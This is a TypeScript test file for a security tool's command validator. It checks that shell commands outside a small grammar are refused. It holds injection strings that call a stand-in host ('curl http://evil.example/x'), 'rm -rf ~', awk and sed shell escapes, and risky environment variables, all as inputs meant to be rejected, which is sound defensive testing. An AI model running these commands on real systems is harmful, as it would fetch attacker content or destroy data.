import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test from 'node:test'

import { CALC_SCRIPT } from '../../src/modules/security/report/calc-script.js'
import { canonicalCommand } from '../../src/modules/security/shell-grammar.js'
import { baseMission } from '../support/security-fixtures.js'
import { proofProblems } from '../support/security-proofs.js'

const hasBash = spawnSync('bash', ['-c', 'true']).status === 0
if (!hasBash) throw new Error('bash é necessário para os testes de gramática')

/** Run canonical text in bash with a fake curl that prints its argv, one token per bracket. */
function argvOf(command: string): string {
  const canonical = canonicalCommand(command, false)
  assert.deepEqual(canonical.problems, [], command)
  const program = `curl() { printf '<%s>' "$@"; echo; }\nexport BASE=http://127.0.0.1:8088 ID=7\n${canonical.text}`
  const run = spawnSync('bash', ['-c', program], { encoding: 'utf8' })
  return run.stdout.trim()
}

test('commands outside the small grammar are refused, whatever bash would make of them', () => {
  const refused = [
    'case x in x) curl http://evil.example/x;; esac',
    'echo @{ ; curl http://evil.example/x ; }',
    "echo \\'; curl http://evil.example/x ; echo \\'",
    "echo x # '\ncurl http://evil.example/x\n#'",
    'echo `echo `curl http://evil.example/x``',
    'echo "a',
    'if true; then curl $BASE/a; fi',
    'for i in 1 2; do curl $BASE/a; done',
    '{ curl $BASE/a; }',
    '(curl $BASE/a)',
    'curl $BASE/a &',
    'cat <<EOF\nx\nEOF',
    'echo a\rcurl http://evil.example/x',
    'echo a curl http://evil.example/x',
    'echo ${BASE:-x}',
    'echo $((1+1))',
  ]
  for (const command of refused) assert.notEqual(proofProblems([command]), '', command)
  assert.notEqual(proofProblems(['echo "a', 'echo b"; curl http://evil.example/x']), '')
})

test('accepted commands are re-serialized and bash runs exactly the parsed tokens', () => {
  assert.equal(
    argvOf('curl -s "$BASE/a?x=1&y=2" -H \'X: a b\''),
    '<-s><http://127.0.0.1:8088/a?x=1&y=2><-H><X: a b>',
  )
  assert.equal(argvOf('curl -s $BASE/a/$ID/b'), '<-s><http://127.0.0.1:8088/a/7/b>')
  assert.equal(argvOf('curl a$ID"b c"\'d e\''), '<a7b cd e>')
  assert.equal(argvOf('curl "it\'s" "a\\"b\\$c"'), `<it's><a"b$c>`)
  assert.equal(argvOf('curl *.txt ~ {a,b} $(echo x*)'), '<*.txt><~><{a,b}><x*>')
  assert.equal(argvOf('echo "$(echo hi)" | curl -d @-'), '<-d><@->')
  assert.equal(argvOf('curl "a\\nb"'), '<a\\nb>')
  const text = canonicalCommand('curl   $BASE/a  -H "X: $ID"', false).text
  assert.equal(text, 'curl "${BASE}/a" -H "X: ${ID}"')
})

test('assignments exist only in the preparation, never inside steps or restorations', () => {
  assert.match(proofProblems(['ID=1; curl $BASE/a/$ID']), /preparacao\.variaveis/)
  assert.match(proofProblems(['export ID=1']), /preparacao\.variaveis/)
  assert.match(proofProblems(['BASE=http://127.0.0.1:8088 curl $BASE/a']), /preparacao\.variaveis/)
  assert.notEqual(
    proofProblems(['curl -s $BASE/a'], {
      preparacao: {
        variaveis: [{ nome: 'BASE', descricao: 'd', bash: 'BASE=http://evil.example' }],
      },
    }),
    '',
  )
  assert.notEqual(
    proofProblems(['curl -s $BASE/a'], {
      preparacao: { variaveis: [{ nome: 'FONTES_1', descricao: 'd', bash: 'FONTES_1=/etc' }] },
    }),
    '',
  )
  for (const command of ['read BASE', 'unset BASE', 'export BASE=x', 'printf -v BASE x'])
    assert.notEqual(proofProblems([command]), '', command)
  for (const nome of [
    'HOSTALIASES',
    'LOCALDOMAIN',
    'RES_OPTIONS',
    'OPENSSL_CONF',
    'WGETRC',
    'SHELLOPTS',
  ])
    assert.notEqual(
      proofProblems(['curl -s $BASE/a'], {
        preparacao: { variaveis: [{ nome, descricao: 'd', bash: `${nome}=x` }] },
      }),
      '',
      nome,
    )
})

test('a restoration is a validated curl or the mission reset, never free prose', () => {
  const active = baseMission({ intensidade: 'ativo', permite_ativo: true })
  const post = 'curl -s -X POST $BASE/a -d x=1'
  for (const text of ['rm -rf ~', 'limpar tudo na mão', 'curl -s $BASE/a; rm -rf ~'])
    assert.match(proofProblems([post], { mission: active, restauracao: text }), /executável/, text)
  assert.equal(
    proofProblems([post], { mission: active, restauracao: 'curl -s -X DELETE $BASE/a/1' }),
    '',
  )
  const reset = 'echo A\necho B'
  const withReset = baseMission({ intensidade: 'ativo', permite_ativo: true, comando_reset: reset })
  assert.equal(proofProblems([post], { mission: withReset, restauracao: reset }), '')
})

test('only the fixed qa-calc helper runs with node; agent scripts and data-file execution are refused', () => {
  for (const command of [
    'node a.mjs',
    'python3 a.py',
    'node -e "1"',
    'node qa-calc.mjs exec',
    'node ./a.mjs',
  ])
    assert.notEqual(
      proofProblems([command], { files: [{ nome: 'a.mjs', conteudo: 'x' }] }),
      '',
      command,
    )
  for (const nome of ['a.mjs', 'a.py', 'a.js', 'a.sh', 'qa-calc.mjs'])
    assert.notEqual(
      proofProblems(['curl -s $BASE/a'], { files: [{ nome, conteudo: 'x' }] }),
      '',
      nome,
    )
  assert.equal(
    proofProblems(['node qa-calc.mjs hmac-sha256 --chave abc --msg hello | head -c 8']),
    '',
  )
  assert.equal(
    proofProblems(['curl -s $BASE/a'], { files: [{ nome: 'dados.json', conteudo: '{"a":1}' }] }),
    '',
  )
})

test('qa-calc computes the documented operations and has no way out', () => {
  const dir = mkdtempSync(join(tmpdir(), 'qa-calc-'))
  writeFileSync(join(dir, 'qa-calc.mjs'), CALC_SCRIPT)
  const run = (args: string[], input = '') =>
    spawnSync('node', ['qa-calc.mjs', ...args], { cwd: dir, encoding: 'utf8', input })
  assert.equal(
    run(['sha256', '--msg', 'abc']).stdout.trim(),
    'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad',
  )
  assert.equal(
    run([
      'hmac-sha256',
      '--chave',
      'key',
      '--msg',
      'The quick brown fox jumps over the lazy dog',
    ]).stdout.trim(),
    'f7bc83f430538424b13298e6aa6fb143ef4d59a14946175997479dbc2d1a3cd8',
  )
  assert.equal(run(['base64url-encode', '--msg', 'a?b>']).stdout.trim(), 'YT9iPg')
  assert.equal(run(['json-get', 'a.b.0'], '{"a":{"b":["x"]}}').stdout.trim(), 'x')
  assert.equal(
    run(['epoch-from-http-date', '--msg', 'Thu, 01 Jan 1970 00:01:00 GMT']).stdout.trim(),
    '60',
  )
  assert.equal(run(['url-encode', '--msg', 'a b&c']).stdout.trim(), 'a%20b%26c')
  const token = run(['jwt-hs256', '--payload', '{"sub":"1"}', '--chave', 'k']).stdout.trim()
  assert.equal(token.split('.').length, 3)
  assert.notEqual(run(['nada']).status, 0)
  assert.doesNotMatch(
    CALC_SCRIPT,
    /child_process|node:net|node:http|fetch\(|writeFile|process\.env/,
  )
})

test('awk and sed only keep their read-only forms, and PowerShell is not authored', () => {
  for (const command of [
    'awk \'BEGIN{print "x" > "out"}\' a.txt',
    'awk \'BEGIN{system("id")}\'',
    'awk \'{print | "sh"}\' a.txt',
    "sed -n '1w out.txt' a.txt",
    "sed 's/a/b/w out.txt' a.txt",
    "sed -e 's/a/b/e' a.txt",
    'sed -f s.sed a.txt',
    'export PATH+=:.',
    'unset PATH',
    'curl.exe -s $BASE/a',
    'iwr $BASE/a',
  ])
    assert.notEqual(proofProblems([command]), '', command)
  for (const command of ["sed -n '2p' a.txt", "sed -E 's/a+/b/g' a.txt", "awk '{print $1}' a.txt"])
    assert.equal(
      proofProblems([command], { files: [{ nome: 'a.txt', conteudo: 'x' }] }),
      '',
      command,
    )
})

test('reserved file names, --missao paths and control characters are refused', () => {
  for (const nome of ['provas.sh', 'rajada-1.mjs', 'qa_x', 'run.sh', 'a.ps1'])
    assert.notEqual(
      proofProblems(['curl -s $BASE/a'], { files: [{ nome, conteudo: 'x' }] }),
      '',
      nome,
    )
  const roteiro = { nome: 'r.json', conteudo: '{"inicio":"$BASE/x","passos":[],"variaveis":[]}' }
  assert.notEqual(
    proofProblems(['qa seguranca navegador --missao ../m.json --roteiro r.json'], {
      files: [roteiro],
    }),
    '',
  )
  assert.equal(
    proofProblems(['qa seguranca navegador --missao m.json --roteiro r.json'], {
      files: [roteiro],
    }),
    '',
  )
  assert.notEqual(
    proofProblems(['node a.mjs'], { files: [{ nome: 'a.mjs', conteudo: 'console.log(1)\u0000' }] }),
    '',
  )
  assert.notEqual(
    proofProblems(['node a.mjs'], { files: [{ nome: 'a.mjs', conteudo: 'console.log(1)\r\n' }] }),
    '',
  )
})
